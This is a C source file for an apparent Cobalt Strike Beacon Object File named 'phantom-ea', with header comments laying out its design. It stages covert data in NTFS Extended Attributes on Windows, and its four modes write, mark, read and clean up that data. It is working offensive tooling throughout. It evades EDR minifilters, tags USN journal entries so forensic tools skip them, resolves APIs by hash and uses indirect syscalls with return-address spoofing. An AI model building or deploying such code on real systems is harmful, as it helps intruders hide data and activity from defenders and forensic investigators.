/*
 * phantom-ea -- NTFS Extended Attribute covert data staging exploiting
 *               the IRP_MJ_CREATE EA embedding path and FSCTL_MARK_HANDLE
 *               USN source tagging.
 *
 * Primitive chain:
 *
 *   (1) NtCreateFile's EaBuffer parameter embeds EA data inside the
 *   IRP_MJ_CREATE request.  This is a structurally distinct I/O path
 *   from NtSetEaFile which generates IRP_MJ_SET_EA.  Minifilters that
 *   register only for IRP_MJ_SET_EA never observe EAs written through
 *   the create path.  Zero IRP_MJ_WRITE, zero IRP_MJ_SET_EA generated.
 *
 *   (2) FSCTL_MARK_HANDLE with USN_SOURCE_AUXILIARY_DATA tags subsequent
 *   USN journal records so forensic tools following Microsoft guidance
 *   to filter auxiliary-flagged entries skip them.
 *
 *   These two evasion layers are independent due to handle sequencing:
 *   the create-path write occurs during file creation (before the handle
 *   exists for marking), while the USN tagging requires a pre-existing
 *   handle.  The operator selects the appropriate mode per situation.
 *
 * Modes:
 *   0 = create-write  (minifilter bypass via EaBuffer in NtCreateFile)
 *   1 = marked-write  (USN tagging via FSCTL_MARK_HANDLE + NtSetEaFile)
 *   2 = read           (NtQueryEaFile -- rarely monitored)
 *   3 = cleanup        (NtSetEaFile with EaValueLength=0 removes entry)
 *
 * Args (operator):
 *   1. short:    mode (0-3)
 *   2. z-string: file path (absolute DOS path)
 *   3. b-binary: payload data (modes 0 and 1 only)
 *
 * Telemetry profile:
 *   Mode 0: IRP_MJ_CREATE only.  Zero IRP_MJ_SET_EA, zero IRP_MJ_WRITE.
 *   Mode 1: IRP_MJ_CREATE + IRP_MJ_FILE_SYSTEM_CONTROL + IRP_MJ_SET_EA.
 *           USN record tagged USN_SOURCE_AUXILIARY_DATA.
 *           Requires SE_MANAGE_VOLUME_NAME (admin/SYSTEM).
 *   Mode 2: IRP_MJ_CREATE + IRP_MJ_QUERY_EA.
 *   Mode 3: IRP_MJ_CREATE + IRP_MJ_SET_EA.
 *
 * x64 only.
 */

#include <windows.h>

#ifdef TEST
#  undef DECLSPEC_IMPORT
#  define DECLSPEC_IMPORT
#endif

#include "beacon.h"

/* Pull NTSTATUS definition. */
#ifndef _NTSTATUS_DEFINED
typedef LONG NTSTATUS;
#define _NTSTATUS_DEFINED
#endif

#define NT_SUCCESS(s) ((NTSTATUS)(s) >= 0)

/* ======================================================================
 * NT structures (defined here to avoid winternl.h dependency)
 * ====================================================================== */

typedef struct {
    USHORT Length;
    USHORT MaximumLength;
    PWSTR  Buffer;
} BOF_USTR;

typedef struct {
    ULONG     Length;
    HANDLE    RootDirectory;
    BOF_USTR *ObjectName;
    ULONG     Attributes;
    PVOID     SecurityDescriptor;
    PVOID     SecurityQualityOfService;
} BOF_OA;

typedef struct {
    union {
        NTSTATUS  Status;
        PVOID     Pointer;
    };
    ULONG_PTR Information;
} BOF_IOSB;

/* FILE_FULL_EA_INFORMATION -- structure for NtCreateFile EaBuffer,
 * NtSetEaFile, and NtQueryEaFile. */
typedef struct _BOF_EA_FULL {
    ULONG  NextEntryOffset;     /* 0 if last entry                     */
    UCHAR  Flags;               /* 0 or FILE_NEED_EA (0x80)            */
    UCHAR  EaNameLength;        /* name length excluding null           */
    USHORT EaValueLength;       /* value length                         */
    CHAR   EaName[1];           /* name + null + value (contiguous)     */
} BOF_EA_FULL;

/* MARK_HANDLE_INFO -- for FSCTL_MARK_HANDLE. */
typedef struct {
    ULONG  UsnSourceInfo;       /* USN_SOURCE_AUXILIARY_DATA = 0x2      */
    HANDLE VolumeHandle;        /* handle to volume (\\.\C:)            */
    ULONG  HandleInfo;          /* 0 for USN source marking             */
} BOF_MARK_INFO;

/* ======================================================================
 * Constants
 * ====================================================================== */

#define BOF_OBJ_CI              0x00000040u   /* OBJ_CASE_INSENSITIVE  */
#define BOF_FILE_OPEN           1u
#define BOF_FILE_OPEN_IF        3u
#define BOF_FILE_OVERWRITE_IF   5u
#define BOF_FILE_SYNC_NONALERT  0x00000020u   /* FILE_SYNCHRONOUS_IO_NONALERT */
#define BOF_FILE_NON_DIR        0x00000040u   /* FILE_NON_DIRECTORY_FILE */

/* Minimum-privilege file access mask bits. */
#define BOF_FA_READ_DATA        0x00000001u
#define BOF_FA_WRITE_DATA       0x00000002u
#define BOF_FA_READ_EA          0x00000008u
#define BOF_FA_WRITE_EA         0x00000010u
#define BOF_FA_WRITE_ATTR       0x00000100u

/* FSCTL / USN constants. */
#define BOF_FSCTL_MARK_HANDLE           0x000900FCu
#define BOF_USN_SOURCE_AUXILIARY_DATA    0x00000002u

/* File share for volume open. */
#define BOF_SHARE_RWD           0x00000007u   /* R | W | DELETE        */

/* EA size limits. */
#define BOF_EA_MAX_VALUE        0xFFF0u       /* ~65520 max EA value   */
#define BOF_EA_READ_BUF         0x10100u      /* 65792 bytes           */

/* NTSTATUS for no-EAs case. */
#define BOF_STATUS_NO_EAS       ((NTSTATUS)0xC0000052L)

/* ======================================================================
 * Infrastructure headers (order matters: resolve -> spoof -> syscall)
 * ====================================================================== */

#include "resolve.h"
#include "spoof.h"
#include "syscall.h"

/* ======================================================================
 * DJB2 hash constants (computed and verified)
 * ====================================================================== */

#define H_NtCreateFile           0x15a5ecdbu
#define H_NtFsControlFile        0xf89ddf61u
#define H_NtQueryEaFile          0x0a07bca3u
#define H_NtSetEaFile            0xe61f57f9u
/* H_NtClose = 0x8b8e133du (resolve.h) */

#define H_RtlAllocateHeap        0xc0b381dau
#define H_RtlFreeHeap            0x70ba71d7u

/* ======================================================================
 * Function pointer types (non-syscall ntdll APIs)
 * ====================================================================== */

typedef PVOID   (NTAPI *FN_RtlAllocateHeap)(HANDLE, ULONG, SIZE_T);
typedef BOOLEAN (NTAPI *FN_RtlFreeHeap)(HANDLE, ULONG, PVOID);

/* ======================================================================
 * NtCreateFile 11-parameter dispatch (exceeds SCALL10 spoof limit).
 * Dispatched through sc_stub (indirect syscall) without the spoof
 * trampoline.  NtCreateFile fires IRP_MJ_CREATE which is unavoidable
 * and benign, so the absence of return-address spoofing on this
 * single call is acceptable.
 * ====================================================================== */

#if defined(_WIN64) && !defined(TEST)

#define ISYSCALL11(e, a1,a2,a3,a4,a5,a6,a7,a8,a9,a10,a11) \
    (sc_prepare(e), ((NTSTATUS (*)(ULONG_PTR,ULONG_PTR,ULONG_PTR,ULONG_PTR, \
        ULONG_PTR,ULONG_PTR,ULONG_PTR,ULONG_PTR,ULONG_PTR,ULONG_PTR, \
        ULONG_PTR))sc_stub)( \
        (ULONG_PTR)(a1),(ULONG_PTR)(a2),(ULONG_PTR)(a3),(ULONG_PTR)(a4), \
        (ULONG_PTR)(a5),(ULONG_PTR)(a6),(ULONG_PTR)(a7),(ULONG_PTR)(a8), \
        (ULONG_PTR)(a9),(ULONG_PTR)(a10),(ULONG_PTR)(a11)))

#else  /* TEST or x86 -- direct call to resolved function address */

typedef NTSTATUS (NTAPI *FN_SC_11)(
    ULONG_PTR, ULONG_PTR, ULONG_PTR, ULONG_PTR, ULONG_PTR,
    ULONG_PTR, ULONG_PTR, ULONG_PTR, ULONG_PTR, ULONG_PTR,
    ULONG_PTR);

#define ISYSCALL11(e, a1,a2,a3,a4,a5,a6,a7,a8,a9,a10,a11) \
    ((FN_SC_11)((e)->fn_addr))( \
        (ULONG_PTR)(a1),(ULONG_PTR)(a2),(ULONG_PTR)(a3),(ULONG_PTR)(a4), \
        (ULONG_PTR)(a5),(ULONG_PTR)(a6),(ULONG_PTR)(a7),(ULONG_PTR)(a8), \
        (ULONG_PTR)(a9),(ULONG_PTR)(a10),(ULONG_PTR)(a11))

#endif

/* Non-zero init -- stability.  Volatile for cli4bofs EAX zeroing. */
static volatile int g_init = 1;

/* ======================================================================
 * Helpers (no CRT dependency)
 * ====================================================================== */

/* Byte-by-byte copy -- prevents compiler from emitting memcpy call. */
static void bof_cpy(volatile BYTE *dst, const BYTE *src, SIZE_T n)
{
    SIZE_T i;
    for (i = 0; i < n; i++) dst[i] = src[i];
}

/* Byte-by-byte zero fill. */
static void bof_zero(volatile BYTE *dst, SIZE_T n)
{
    SIZE_T i;
    for (i = 0; i < n; i++) dst[i] = 0;
}

/* Build NT object path (\??\<dos_path>) from operator-supplied DOS path. */
static int build_nt_path(const char *dos, int dosLen,
                         wchar_t *buf, int bufMax,
                         BOF_USTR *us)
{
    int i, pos = 0;
    if (bufMax < 6) return 0;
    buf[pos++] = L'\\';
    buf[pos++] = L'?';
    buf[pos++] = L'?';
    buf[pos++] = L'\\';
    for (i = 0; i < dosLen && dos[i] && pos < bufMax - 1; i++)
        buf[pos++] = (wchar_t)(unsigned char)dos[i];
    buf[pos] = L'\0';
    us->Length        = (USHORT)(pos * sizeof(wchar_t));
    us->MaximumLength = us->Length + sizeof(wchar_t);
    us->Buffer        = buf;
    return 1;
}

/* Get process heap from PEB (zero string residue, zero API resolution). */
static HANDLE get_process_heap(void)
{
#ifdef _WIN64
    return *(HANDLE *)((BYTE *)__readgsqword(0x60) + 0x30);
#else
    return *(HANDLE *)((BYTE *)(ULONG_PTR)__readfsdword(0x30) + 0x18);
#endif
}

/*
 * build_ea_buffer -- allocate and fill a FILE_FULL_EA_INFORMATION.
 *
 * Layout: [header 8 bytes][name nameLen bytes][null 1 byte][value valueLen bytes]
 * Returns total buffer length, or 0 on failure.
 * *out receives heap-allocated buffer; caller must free via pFree(heap, 0, ptr).
 */
static ULONG build_ea_buffer(BYTE **out,
                             const char *name, UCHAR nameLen,
                             const char *value, USHORT valueLen,
                             FN_RtlAllocateHeap pAlloc, HANDLE heap)
{
    ULONG total;
    BYTE *buf;
    BOF_EA_FULL *ea;

    *out = NULL;
    total = 8u + (ULONG)nameLen + 1u + (ULONG)valueLen;

    buf = (BYTE *)pAlloc(heap, 0x08u /* HEAP_ZERO_MEMORY */, (SIZE_T)total);
    if (!buf) return 0;

    ea = (BOF_EA_FULL *)buf;
    ea->NextEntryOffset = 0;        /* single entry */
    ea->Flags           = 0;
    ea->EaNameLength    = nameLen;
    ea->EaValueLength   = valueLen;

    bof_cpy((volatile BYTE *)ea->EaName, (const BYTE *)name, nameLen);
    ea->EaName[nameLen] = '\0';

    if (valueLen > 0 && value)
        bof_cpy((volatile BYTE *)(ea->EaName + nameLen + 1),
                (const BYTE *)value, valueLen);

    *out = buf;
    return total;
}

/* ======================================================================
 * go() -- BOF entry point
 * ====================================================================== */

void go(char *args, int len)
{
    /* ---- Null-args guard (CLAUDE.md mandate) ----------------------- */
    if (!args || len < 2) {
        BeaconPrintf(CALLBACK_ERROR, "no args");
        g_init = 0;
        return;
    }

#ifndef _WIN64
    (void)args; (void)len;
    BeaconPrintf(CALLBACK_ERROR, "x64 only");
    g_init = 0;
    return;
#else
    /* ---- Local variables -------------------------------------------- */
    {
    datap       parser;
    short       mode;
    char       *path     = NULL;
    int         pathLen  = 0;
    char       *data     = NULL;
    int         dataLen  = 0;

    PVOID       ntdll    = NULL;
    SC_ENTRY    sc_cf;              /* NtCreateFile                    */
    SC_ENTRY    sc_fc;              /* NtFsControlFile                 */
    SC_ENTRY    sc_se;              /* NtSetEaFile                     */
    SC_ENTRY    sc_qe;              /* NtQueryEaFile                   */
    SC_ENTRY    sc_cl;              /* NtClose                         */

    FN_RtlAllocateHeap pAlloc = NULL;
    FN_RtlFreeHeap     pFree  = NULL;
    HANDLE      hHeap    = NULL;

    HANDLE      hFile    = NULL;
    HANDLE      hVol     = NULL;
    NTSTATUS    st;
    BYTE       *eaBuf    = NULL;
    ULONG       eaLen    = 0;

    wchar_t     ntPath[300];
    BOF_USTR    us;
    BOF_OA      oa;
    BOF_IOSB    iosb;

    /* Stack-construct EA name (zero string residue).
     * Single character 'd' -- short, unremarkable, blends with any
     * application-generated EA data. */
    char eaName[2];
    eaName[0] = 'd';
    eaName[1] = '\0';

    /* ---- Parse operator arguments ---------------------------------- */
    BeaconDataParse(&parser, args, len);
    mode = BeaconDataShort(&parser);
    path = BeaconDataExtract(&parser, &pathLen);

    if (!path || pathLen <= 1) {
        BeaconPrintf(CALLBACK_ERROR, "no path");
        g_init = 0; return;
    }

    if (mode == 0 || mode == 1) {
        data = BeaconDataExtract(&parser, &dataLen);
        if (!data || dataLen <= 0) {
            BeaconPrintf(CALLBACK_ERROR, "no data");
            g_init = 0; return;
        }
        if ((DWORD)dataLen > BOF_EA_MAX_VALUE) {
            BeaconPrintf(CALLBACK_ERROR, "too large");
            g_init = 0; return;
        }
    }

    /* ---- Module resolution (PEB walk, zero strings) ---------------- */
    ntdll = resolve_module(H_NTDLL_DLL);
    if (!ntdll) {
        BeaconPrintf(CALLBACK_ERROR, "e0");
        g_init = 0; return;
    }

    /* ---- NT API resolution (SSN + function address) ---------------- */
    if (!sc_resolve(ntdll, H_NtCreateFile,    &sc_cf) ||
        !sc_resolve(ntdll, H_NtFsControlFile, &sc_fc) ||
        !sc_resolve(ntdll, H_NtSetEaFile,     &sc_se) ||
        !sc_resolve(ntdll, H_NtQueryEaFile,   &sc_qe) ||
        !sc_resolve(ntdll, H_NtClose,         &sc_cl)) {
        BeaconPrintf(CALLBACK_ERROR, "e1");
        g_init = 0; return;
    }

    /* ---- Indirect syscall gadget + return-address spoof ------------ */
    if (!sc_init_gadget(ntdll)) {
        BeaconPrintf(CALLBACK_ERROR, "e2");
        g_init = 0; return;
    }
    init_spoof(sc_cl.fn_addr);

    /* ---- Heap API resolution (ntdll, zero strings) ----------------- */
    pAlloc = (FN_RtlAllocateHeap)resolve_export(ntdll, H_RtlAllocateHeap);
    pFree  = (FN_RtlFreeHeap)resolve_export(ntdll, H_RtlFreeHeap);
    hHeap  = get_process_heap();
    if (!pAlloc || !pFree || !hHeap) {
        BeaconPrintf(CALLBACK_ERROR, "e3");
        g_init = 0; return;
    }

    /* ---- Build NT object path (\??\<dos_path>) --------------------- */
    if (!build_nt_path(path, pathLen, ntPath, 300, &us)) {
        BeaconPrintf(CALLBACK_ERROR, "e4");
        g_init = 0; return;
    }
    bof_zero((volatile BYTE *)&oa, sizeof(oa));
    oa.Length     = sizeof(oa);
    oa.ObjectName = &us;
    oa.Attributes = BOF_OBJ_CI;

    /* ================================================================
     * MODE 0: Create-path EA write (minifilter bypass)
     *
     * NtCreateFile with EaBuffer embeds the EA data in the
     * IRP_MJ_CREATE parameters.  Minifilters registered only for
     * IRP_MJ_SET_EA never see this data.
     *
     * Telemetry: IRP_MJ_CREATE only.
     *   Zero IRP_MJ_WRITE.
     *   Zero IRP_MJ_SET_EA.
     *   USN: USN_REASON_FILE_CREATE (not tagged as auxiliary).
     * ================================================================ */
    if (mode == 0) {
        eaLen = build_ea_buffer(&eaBuf, eaName, 1,
                                data, (USHORT)dataLen, pAlloc, hHeap);
        if (!eaLen || !eaBuf) {
            BeaconPrintf(CALLBACK_ERROR, "e5");
            g_init = 0; return;
        }

        bof_zero((volatile BYTE *)&iosb, sizeof(iosb));
        st = ISYSCALL11(&sc_cf,
            &hFile,
            BOF_FA_WRITE_DATA | BOF_FA_WRITE_EA |
                BOF_FA_WRITE_ATTR | SYNCHRONIZE,
            &oa,
            &iosb,
            NULL,                               /* AllocationSize      */
            FILE_ATTRIBUTE_NORMAL,
            0,                                  /* ShareAccess (excl.) */
            BOF_FILE_OVERWRITE_IF,
            BOF_FILE_SYNC_NONALERT | BOF_FILE_NON_DIR,
            eaBuf,
            eaLen);

        pFree(hHeap, 0, eaBuf); eaBuf = NULL;

        if (!NT_SUCCESS(st)) {
            BeaconPrintf(CALLBACK_ERROR, "0x%08lx", (unsigned long)st);
            g_init = 0; return;
        }

        ISYSCALL1(&sc_cl, hFile); hFile = NULL;
        BeaconPrintf(CALLBACK_OUTPUT, "W %d", dataLen);
        g_init = 0; return;
    }

    /* ================================================================
     * MODE 1: Marked EA write (USN forensic tagging)
     *
     * Open/create file -> open volume handle -> FSCTL_MARK_HANDLE
     * with USN_SOURCE_AUXILIARY_DATA -> NtSetEaFile.
     *
     * IRP_MJ_SET_EA fires (visible to minifilters), but the
     * corresponding USN journal record is tagged for forensic
     * filtering.  Requires SE_MANAGE_VOLUME_NAME (admin/SYSTEM).
     *
     * Telemetry: IRP_MJ_CREATE + IRP_MJ_FILE_SYSTEM_CONTROL +
     *            IRP_MJ_SET_EA.
     *   USN: USN_REASON_EA_CHANGE tagged USN_SOURCE_AUXILIARY_DATA.
     * ================================================================ */
    if (mode == 1) {

        /* Validate drive-letter path (needed for volume handle). */
        if (pathLen < 3 || path[1] != ':') {
            BeaconPrintf(CALLBACK_ERROR, "drive path required");
            g_init = 0; return;
        }

        /* Step 1: Open or create target file. */
        bof_zero((volatile BYTE *)&iosb, sizeof(iosb));
        st = ISYSCALL11(&sc_cf,
            &hFile,
            BOF_FA_WRITE_EA | SYNCHRONIZE,
            &oa,
            &iosb,
            NULL,
            FILE_ATTRIBUTE_NORMAL,
            0,                                  /* ShareAccess (excl.) */
            BOF_FILE_OPEN_IF,
            BOF_FILE_SYNC_NONALERT | BOF_FILE_NON_DIR,
            NULL, 0);

        if (!NT_SUCCESS(st)) {
            BeaconPrintf(CALLBACK_ERROR, "0x%08lx", (unsigned long)st);
            g_init = 0; return;
        }

        /* Step 2: Open volume handle (for MARK_HANDLE_INFO).
         * Construct \??\X: from first character of DOS path. */
        {
            wchar_t  volNt[8];
            BOF_USTR volUs;
            BOF_OA   volOa;
            BOF_IOSB volIosb;

            volNt[0] = L'\\'; volNt[1] = L'?'; volNt[2] = L'?';
            volNt[3] = L'\\';
            volNt[4] = (wchar_t)(unsigned char)path[0];
            volNt[5] = L':';
            volNt[6] = L'\0';

            volUs.Length        = 12;   /* 6 wchars * 2 */
            volUs.MaximumLength = 14;
            volUs.Buffer        = volNt;

            bof_zero((volatile BYTE *)&volOa, sizeof(volOa));
            volOa.Length     = sizeof(volOa);
            volOa.ObjectName = &volUs;
            volOa.Attributes = BOF_OBJ_CI;

            bof_zero((volatile BYTE *)&volIosb, sizeof(volIosb));
            st = ISYSCALL11(&sc_cf,
                &hVol,
                BOF_FA_READ_DATA | SYNCHRONIZE,
                &volOa,
                &volIosb,
                NULL,
                0,                              /* FileAttributes      */
                BOF_SHARE_RWD,
                BOF_FILE_OPEN,
                BOF_FILE_SYNC_NONALERT,
                NULL, 0);

            if (!NT_SUCCESS(st)) {
                BeaconPrintf(CALLBACK_ERROR, "v: 0x%08lx", (unsigned long)st);
                goto cleanup;
            }
        }

        /* Step 3: FSCTL_MARK_HANDLE to tag subsequent USN entries. */
        {
            BOF_MARK_INFO mi;
            bof_zero((volatile BYTE *)&mi, sizeof(mi));
            mi.UsnSourceInfo = BOF_USN_SOURCE_AUXILIARY_DATA;
            mi.VolumeHandle  = hVol;
            mi.HandleInfo    = 0;

            bof_zero((volatile BYTE *)&iosb, sizeof(iosb));
            st = ISYSCALL10(&sc_fc,
                hFile,
                NULL, NULL, NULL,               /* Event, APC, Context */
                &iosb,
                BOF_FSCTL_MARK_HANDLE,
                &mi, (ULONG)sizeof(mi),
                NULL, 0);

            if (!NT_SUCCESS(st)) {
                BeaconPrintf(CALLBACK_ERROR, "m: 0x%08lx", (unsigned long)st);
                goto cleanup;
            }
        }

        /* Step 4: NtSetEaFile -- USN entry will carry auxiliary tag. */
        eaLen = build_ea_buffer(&eaBuf, eaName, 1,
                                data, (USHORT)dataLen, pAlloc, hHeap);
        if (!eaLen || !eaBuf) {
            BeaconPrintf(CALLBACK_ERROR, "e5");
            goto cleanup;
        }

        bof_zero((volatile BYTE *)&iosb, sizeof(iosb));
        st = ISYSCALL4(&sc_se, hFile, &iosb, eaBuf, eaLen);
        pFree(hHeap, 0, eaBuf); eaBuf = NULL;

        if (!NT_SUCCESS(st)) {
            BeaconPrintf(CALLBACK_ERROR, "s: 0x%08lx", (unsigned long)st);
            goto cleanup;
        }

        ISYSCALL1(&sc_cl, hVol);  hVol  = NULL;
        ISYSCALL1(&sc_cl, hFile); hFile = NULL;
        BeaconPrintf(CALLBACK_OUTPUT, "M %d", dataLen);
        g_init = 0; return;
    }

    /* ================================================================
     * MODE 2: Read EA data
     *
     * NtCreateFile(FILE_OPEN) -> NtQueryEaFile -> parse + output.
     *
     * Telemetry: IRP_MJ_CREATE + IRP_MJ_QUERY_EA.
     *   IRP_MJ_QUERY_EA is almost never monitored by EDR products.
     * ================================================================ */
    if (mode == 2) {
        BYTE        *readBuf = NULL;
        BOF_EA_FULL *ea;
        BYTE        *readEnd;

        bof_zero((volatile BYTE *)&iosb, sizeof(iosb));
        st = ISYSCALL11(&sc_cf,
            &hFile,
            BOF_FA_READ_EA | SYNCHRONIZE,
            &oa,
            &iosb,
            NULL,
            FILE_ATTRIBUTE_NORMAL,
            FILE_SHARE_READ | FILE_SHARE_WRITE,
            BOF_FILE_OPEN,
            BOF_FILE_SYNC_NONALERT | BOF_FILE_NON_DIR,
            NULL, 0);

        if (!NT_SUCCESS(st)) {
            BeaconPrintf(CALLBACK_ERROR, "0x%08lx", (unsigned long)st);
            g_init = 0; return;
        }

        /* Allocate read buffer (covers max EA per file). */
        readBuf = (BYTE *)pAlloc(hHeap, 0x08u, (SIZE_T)BOF_EA_READ_BUF);
        if (!readBuf) {
            BeaconPrintf(CALLBACK_ERROR, "e5");
            goto cleanup;
        }

        bof_zero((volatile BYTE *)&iosb, sizeof(iosb));
        st = ISYSCALL9(&sc_qe,
            hFile, &iosb,
            readBuf, (ULONG)BOF_EA_READ_BUF,
            0,                          /* ReturnSingleEntry = FALSE */
            NULL, 0,                    /* EaList, EaListLength      */
            NULL,                       /* EaIndex                   */
            1);                         /* RestartScan = TRUE        */

        if (!NT_SUCCESS(st)) {
            pFree(hHeap, 0, readBuf);
            if (st == BOF_STATUS_NO_EAS)
                BeaconPrintf(CALLBACK_ERROR, "no data");
            else
                BeaconPrintf(CALLBACK_ERROR, "q: 0x%08lx", (unsigned long)st);
            goto cleanup;
        }

        /* Parse EA chain, find entry matching our name. */
        ea = (BOF_EA_FULL *)readBuf;
        readEnd = readBuf + BOF_EA_READ_BUF;

        for (;;) {
            /* Bounds safety: ensure header is within buffer. */
            if ((BYTE *)ea + 8 > readEnd) {
                BeaconPrintf(CALLBACK_ERROR, "not found");
                break;
            }
            if (ea->EaNameLength == 1 && ea->EaName[0] == eaName[0]) {
                char *val = ea->EaName + ea->EaNameLength + 1;
                if ((BYTE *)val + ea->EaValueLength <= readEnd) {
                    BeaconOutput(CALLBACK_OUTPUT, val,
                                 (int)ea->EaValueLength);
                    BeaconPrintf(CALLBACK_OUTPUT, "R %d",
                                 (int)ea->EaValueLength);
                } else {
                    BeaconPrintf(CALLBACK_ERROR, "truncated");
                }
                break;
            }
            if (ea->NextEntryOffset == 0) {
                BeaconPrintf(CALLBACK_ERROR, "not found");
                break;
            }
            /* Advance with bounds check. */
            {
                BOF_EA_FULL *next = (BOF_EA_FULL *)
                    ((BYTE *)ea + ea->NextEntryOffset);
                if ((BYTE *)next >= readEnd || (BYTE *)next <= (BYTE *)ea) {
                    BeaconPrintf(CALLBACK_ERROR, "not found");
                    break;
                }
                ea = next;
            }
        }

        pFree(hHeap, 0, readBuf);
        ISYSCALL1(&sc_cl, hFile); hFile = NULL;
        g_init = 0; return;
    }

    /* ================================================================
     * MODE 3: Cleanup (remove EA attribute)
     *
     * NtSetEaFile with EaValueLength=0 deletes the named entry.
     *
     * Telemetry: IRP_MJ_CREATE + IRP_MJ_SET_EA.
     * ================================================================ */
    if (mode == 3) {
        bof_zero((volatile BYTE *)&iosb, sizeof(iosb));
        st = ISYSCALL11(&sc_cf,
            &hFile,
            BOF_FA_WRITE_EA | SYNCHRONIZE,
            &oa,
            &iosb,
            NULL,
            FILE_ATTRIBUTE_NORMAL,
            FILE_SHARE_READ,
            BOF_FILE_OPEN,
            BOF_FILE_SYNC_NONALERT | BOF_FILE_NON_DIR,
            NULL, 0);

        if (!NT_SUCCESS(st)) {
            BeaconPrintf(CALLBACK_ERROR, "0x%08lx", (unsigned long)st);
            g_init = 0; return;
        }

        /* EA with EaValueLength=0 removes the named entry from $EA. */
        eaLen = build_ea_buffer(&eaBuf, eaName, 1,
                                NULL, 0, pAlloc, hHeap);
        if (!eaLen || !eaBuf) {
            BeaconPrintf(CALLBACK_ERROR, "e5");
            goto cleanup;
        }

        bof_zero((volatile BYTE *)&iosb, sizeof(iosb));
        st = ISYSCALL4(&sc_se, hFile, &iosb, eaBuf, eaLen);
        pFree(hHeap, 0, eaBuf); eaBuf = NULL;

        if (!NT_SUCCESS(st)) {
            BeaconPrintf(CALLBACK_ERROR, "c: 0x%08lx", (unsigned long)st);
            goto cleanup;
        }

        ISYSCALL1(&sc_cl, hFile); hFile = NULL;
        BeaconPrintf(CALLBACK_OUTPUT, "C ok");
        g_init = 0; return;
    }

    /* Unknown mode. */
    BeaconPrintf(CALLBACK_ERROR, "mode: 0-3");
    g_init = 0; return;

    /* ---- Shared error cleanup -------------------------------------- */
cleanup:
    if (eaBuf && pFree && hHeap) pFree(hHeap, 0, eaBuf);
    if (hVol)  ISYSCALL1(&sc_cl, hVol);
    if (hFile) ISYSCALL1(&sc_cl, hFile);
    g_init = 0;

    } /* end of variable scope block */
#endif /* _WIN64 */
}
